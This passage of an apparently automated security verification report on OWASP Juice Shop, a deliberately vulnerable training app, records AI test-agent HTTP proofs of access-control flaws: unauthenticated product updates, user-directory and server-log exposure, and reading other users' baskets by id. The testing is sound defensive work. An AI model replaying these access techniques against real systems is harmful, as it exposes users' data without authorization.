GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"TestProduct-vrff5add9ea","description":"vrff5add9ea4f3f45c5","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-24T12:14:46.955Z","updatedAt":"2026-12-24T12:14:55.782Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks authorization; an unauthenticated caller can update a product's description that the owner created."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-068-f0c081507552b68c-exchanges.json`, `evidence/T-068-f0c081507552b68c-poc.har`, `evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-1.png`, `evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-2.png` · [test details](#details-t-068)

<a id="t-102"></a>
#### 🟥 T-102 · User directory exposed to any authenticated — routes/authenticatedUsers.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-24 12:19 UTC | [F-102](../assessment/appsec-assessment-juice-shop-standard.html#t-102) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-102; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 9382 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 9382 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 9382 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| 6 | `GET /rest/user/vrf90cee2693b6dbc56` | anonymous | 500, 2460 bytes |
| **11** | `GET /rest/user/authentication-details` | account-1 | 200, 9382 bytes |

##### Evidence images

![Evidence image evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-1.png](evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-1.png)

![Evidence image evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-3.png](evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-3.png)

![Evidence image evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-explanation-1.png](evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-102-f8465e73a0f4b283-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 3, 4.

```text
Test agent's account: A normal, low-privileged customer token suffices to call GET /rest/user/authentication-details and get the full user directory, including the admin account's own record, same as an admin token gets. A request with no token at all is rejected. This shows the route checks only for 'logged in', not 'privileged', exposing every user's auth-related data to any authenticated customer.
```

**Normal request · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 9382 bytes

```text
Test agent: Privileged account (admin-1) calls the route as baseline
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Outcome · step 11** · `GET /rest/user/authentication-details` as account-1 → 200, 9382 bytes

```text
Test agent: Low-privileged customer (account-1) gets the full directory, including admin's record
⟦"email":"admin@juice-sh.op"⟧: admin's own email disclosed to a non-admin caller
⟦"role":"admin"⟧: confirms disclosed record belongs to a privileged account
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"id":1,"username":"",⟦"email":"admin@juice-sh.op"⟧,"password":"[credential withheld]",⟦"role":"admin"⟧,"deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png","totpSecret":"","isActive":true,"createdAt":"2026-12-24T09:56:39.270Z","updatedAt":"2026-12-24T09:56:39.270Z","deletedAt":null,"lastLoginTime":1798109354}
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Request with no credentials at all is rejected, so the route is not fully public
⟦No Authorization header was found⟧: flaw is missing role check, not missing auth entirely
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

<h2><em>401</em> UnauthorizedError: ⟦No Authorization header was found⟧</h2>
```

**Attack · step 3** (normal account calls the privileged function) · `GET /rest/user/authentication-details` as account-1 → 200, 9382 bytes

```text
Compared with the normal request in step 2: same status 200, the identical answer, compared in code over the whole body, which is not kept.
```

```http
GET /rest/user/authentication-details HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

[body not kept: compared in code only (VER-057), 9382 bytes]
```

**Attack · step 4** (normal account calls the privileged function) · `GET /rest/user/authentication-details` as account-2 → 200, 9382 bytes

```text
Compared with the normal request in step 2: same status 200, the identical answer, compared in code over the whole body, which is not kept.
```

```http
GET /rest/user/authentication-details HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

[body not kept: compared in code only (VER-057), 9382 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 9382 B · 401, 972 B · 500, 2460 B

the agent said: "A normal customer token can access the authentication-details route returning all users' records, a function that should be restricted to privileged accounts."
```

</details>

Cross-run key `routes/authenticatedusers.ts|CWE-862` · files: `evidence/T-102-f8465e73a0f4b283-exchanges.json`, `evidence/T-102-f8465e73a0f4b283-poc.har`, `evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-1.png`, `evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-http-3.png`, `evidence/T-102-f8465e73a0f4b283-user-directory-exposed-to-any-authenticated-explanation-1…` · [test details](#details-t-102)

<a id="t-114"></a>
#### 🟥 T-114 · Unauthenticated directory listing and download of server logs — server.ts:304

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-548 · access control | clear | 2026-12-24 12:24 UTC | [F-114](../assessment/appsec-assessment-juice-shop-standard.html#t-114) |

**What the test showed:** Directory listing, because without a login, GET /support/logs returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 200 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-114; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /support/logs` | account-1 | 200, 8893 bytes |
| **3** | `GET /support/logs` | anonymous | 200, 8893 bytes |
| **4** | `GET /support/vrf282c12e37ebac183` | anonymous | 200, 9984 bytes |
| 10 | `GET /support/logs` | account-1 | 200, 8893 bytes |

##### Exploit in the application

![Application screenshot evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server.png](evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server.png)

```text
Rendered from a recorded response; scripts and external resources disabled. Illustrates recorded step 3. View as anonymous.
```


##### Evidence images

![Evidence image evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-1.png](evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-1.png)

![Evidence image evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-4.png](evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-http-4.png)

![Evidence image evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-explanation-2.png](evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-114-f110198d3e9afffc-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Anonymously, GET /support/logs returns a 200 directory listing page titled listing directory /support/logs, exposing server logs. Authenticated account-1 gets an identically sized 8893 byte response, but that body and the control response were only compared in code (VER-057), not captured as text, so only the attack step has a visible excerpt.
```

**Normal request · step 2** · `GET /support/logs` as account-1 → 200, 8893 bytes

```text
Test agent: Authenticated account-1 requests the logs directory
```

```http
GET /support/logs HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /support/logs` as anonymous → 200, 8893 bytes

```text
Test agent: Same request sent anonymously, with no credentials
⟦GET /support/logs HTTP/1.1⟧: The exact unauthenticated request that triggered the exposure
⟦<title>listing directory /support/logs</title>⟧: Shows the anonymous request received the logs directory listing page
```

```http
⟦GET /support/logs HTTP/1.1⟧

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦<title>listing directory /support/logs</title>⟧
```

**Control · step 4** · `GET /support/vrf282c12e37ebac183` as anonymous → 200, 9984 bytes

```text
Test agent: Unrelated neighboring path requested anonymously as a negative control
```

```http
GET /support/vrf282c12e37ebac183 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 200.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs
Responses  crafted 200, 8893 B · 200, 9984 B

the agent said: "GET /support/logs returns a directory listing without authentication, same as with credentials, proving no access control."
```

</details>

Cross-run key `server.ts|CWE-548` · files: `evidence/T-114-f110198d3e9afffc-exchanges.json`, `evidence/T-114-f110198d3e9afffc-poc.har`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server.…`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-…`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-…`, `evidence/T-114-f110198d3e9afffc-unauthenticated-directory-listing-and-download-of-server-…` · [test details](#details-t-114)

<a id="t-125"></a>
#### 🟥 T-125 · Authentication details endpoint lists all users to any logged-in — server.ts:638

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-24 12:30 UTC | [F-125](../assessment/appsec-assessment-juice-shop-standard.html#t-125) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-125; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 9382 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 9382 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 9382 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrf6ac57099770510fc` | anonymous | 500, 2460 bytes |

##### Evidence images

![Evidence image evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-http-1.png](evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-http-1.png)

![Evidence image evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-http-2.png](evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-125-47f4663e0bfe8b25-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: An authenticated non-admin customer (account-1, account-2) calling GET /rest/user/authentication-details receives a response byte-identical (9382 bytes, HTTP 200) to the one the admin account receives, showing the endpoint does not filter by caller role and leaks all user records to any logged-in user. Without credentials the same path is rejected (401), confirming the leak is gated only on being…
```

**Control · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 9382 bytes

```text
Test agent: Admin reads the authentication-details endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Outcome · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 9382 bytes

```text
Test agent: Normal account-1 reads the same endpoint and gets an identical-size response
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Outcome · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 9382 bytes

```text
Test agent: Normal account-2 reads the same endpoint and also gets the identical-size response
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to the same endpoint is rejected
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**Control · step 6** · `GET /rest/user/vrf6ac57099770510fc` as anonymous → 500, 2460 bytes

```text
Test agent: Request to an unrelated random path (with marker) returns a different error, ruling out a generic identical-size respon…
```

```http
GET /rest/user/vrf6ac57099770510fc HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 9382 B · 401, 972 B · 500, 2460 B

the agent said: "Any authenticated normal account can read /rest/user/authentication-details and gets all user records including other accounts' data, same as admin would."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-125-47f4663e0bfe8b25-exchanges.json`, `evidence/T-125-47f4663e0bfe8b25-poc.har`, `evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-ht…`, `evidence/T-125-47f4663e0bfe8b25-authentication-details-endpoint-lists-all-users-to-any-ht…` · [test details](#details-t-125)

<a id="t-013"></a>
#### 🟦 T-013 · Insecure Direct Object Reference

**Confirmed in code** (AppSec Analyzer, static analysis) · 🔴 Critical, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, which names an existing basket by id in its path.

**Limits:** 3 of 3 locations tested. Undecided at `routes/order.ts:148`, `routes/order.ts:150`, `routes/order.ts:157`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-013)

##### 🟦 Location routes/order.ts:148

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 11:28 UTC | [F-013](../assessment/appsec-assessment-juice-shop-standard.html#t-013) |

Runtime test: no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, which names an existing basket by id in its path.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **7** | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **8** | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **9** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-013-32a8cad8c35362d0-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 7** · `GET /rest/user/whoami` as account-2 → 200, 121 bytes

```http
GET /rest/user/whoami HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":3,"email":"bender@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**Step 8** · `GET /rest/user/whoami` as account-1 → 200, 118 bytes

```http
GET /rest/user/whoami HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{"id":2,"email":"jim@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

**Step 9** · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, which names an existing basket by id in its path.

Cross-run key `routes/order.ts|CWE-639` · files: `evidence/T-013-32a8cad8c35362d0-poc.har`, `evidence/T-013-32a8cad8c35362d0-insecure-direct-object-reference-http-1.png`

##### 🟦 Location routes/order.ts:150

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 11:32 UTC | [F-013](../assessment/appsec-assessment-juice-shop-standard.html#t-013) |

Runtime test: no result. Agent's assessment: The plan for the cross-identity-contrast proof was accepted (step 10) and the preparation route for account-2 to create its own basket was evidenced (step 15), but the remaining decision budget is exhausted before the required sequence (ac….

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The plan for the cross-identity-contrast proof was accepted (step 10) and the preparation route for account-2 to create its own basket was evidenced (step 15), but the remaining decision budget is exhausted before the r….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "Checkout POST /rest/basket/:id/checkout trusts req.body.UserId over session identity to credit wallet bonus points; an attacker (account-1) can send account-2's UserId in the body to affect account-2's state, observable via GET /rest/basket/:id/checkout."
```

</details>

Cross-run key `routes/order.ts|CWE-639`

##### 🟦 Location routes/order.ts:157

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:34 UTC | [F-013](../assessment/appsec-assessment-juice-shop-standard.html#t-013) |

Runtime test: no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, where :id is the attacker's own basket id and the alleged IDOR is in req.body.UserId affecting WalletModel rows keyed by UserId (not in the path).

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding's only registered route is POST /rest/basket/:id/checkout, where :id is the attacker's own basket id and the alleged IDOR is in req.body.UserId affecting WalletModel rows keyed by UserId (not in the path).

Cross-run key `routes/order.ts|CWE-639`

<a id="t-003"></a>
#### 🟦 T-003 · Missing object ownership checks across address, basket, coupon, order and review

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

**Limits:** 9 of 9 locations tested. Undecided at `routes/basket.ts:19`, `server.ts:456`, `server.ts:640`, `server.ts:480`, `routes/coupon.ts:18`, `routes/order.ts:35`, `routes/updateProductReviews.ts:18`, `server.ts:641`, `server.ts:642`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-003)

##### 🟦 Location routes/basket.ts:19 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 11:36 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| 4 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **5** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **6** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **7** | `GET /rest/basket/3` | account-1 | 200, 793 bytes |
| **8** | `GET /rest/basket/3` | anonymous | 401, 972 bytes |
| **11** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-530e259d12ed1274-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**Normal request · step 7** (owner reads its record) · `GET /rest/basket/3` as account-1 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**Attack · step 6** (another account reads the owner's record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```text
Compared with the normal request in step 7: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**Control · step 8** (without login) · `GET /rest/basket/3` as anonymous → 401, 972 bytes

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: No Authorization header was found OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: No Authorization header was found
```

**Control · step 11** (without login) · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: No Authorization header was found OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 8 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "A logged-in user can read another user's basket by id, since GET /rest/basket/:id does not check ownership."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-530e259d12ed1274-poc.har`, `evidence/T-003-530e259d12ed1274-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location routes/basket.ts:19 · variant-007

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-24 11:38 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **4** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **5** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **6** | `GET /rest/basket/3` | account-1 | 200, 793 bytes |
| **8** | `GET /rest/basket/3` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-65ff4f12dd2de6db-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An authenticated user (account-1, UserId=2) requested another user's basket by id (/rest/basket/3) and received the full basket belonging to account-2 (UserId=3), identical to what account-2 sees for its own basket. The same request without any credentials was rejected with 401, showing the only check performed is for a valid session, not for ownership of the basket id.
```

**Normal request · step 4** · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```text
Test agent: account-1 reads its own basket (id=2)
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"coupon":null,"UserId":2,"createdAt":"2026-12-24T09:56:39.536Z"
```

**Normal request · step 5** · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id=3)
```

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"coupon":null,"UserId":3,"createdAt":"2026-12-24T09:56:39.536Z"
```

**Attack · step 6** · `GET /rest/basket/3` as account-1 → 200, 793 bytes

```text
